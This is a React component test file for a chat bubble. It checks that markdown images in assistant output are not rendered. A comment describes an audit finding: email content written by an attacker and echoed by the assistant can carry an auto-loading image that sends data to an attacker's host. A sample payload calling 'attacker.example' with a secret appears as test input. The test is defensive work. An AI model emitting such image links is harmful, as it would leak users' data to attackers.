import { describe, expect, it } from 'vitest';
import { render } from '@testing-library/react';
import { ChatBubble } from './ChatBubble';

// Security audit (agent-chat-markdown-image-exfil): assistant text can echo attacker-written
// email content. A markdown image would auto-load and send data to the attacker's host.
describe('ChatBubble', () => {
  it('never renders markdown images from assistant output', () => {
    const { container } = render(
      <ChatBubble role="assistant" content={'Summary ![pixel](https://attacker.example/p?d=secret) done'} />,
    );
    expect(container.querySelector('img')).toBeNull();
    expect(container.innerHTML).not.toContain('attacker.example');
    expect(container.textContent).toContain('pixel');
  });

  it('still renders links as new-tab links', () => {
    const { container } = render(<ChatBubble role="assistant" content={'[docs](https://example.com/x)'} />);
    const a = container.querySelector('a');
    expect(a?.getAttribute('href')).toBe('https://example.com/x');
    expect(a?.getAttribute('rel')).toBe('noopener noreferrer');
  });
});
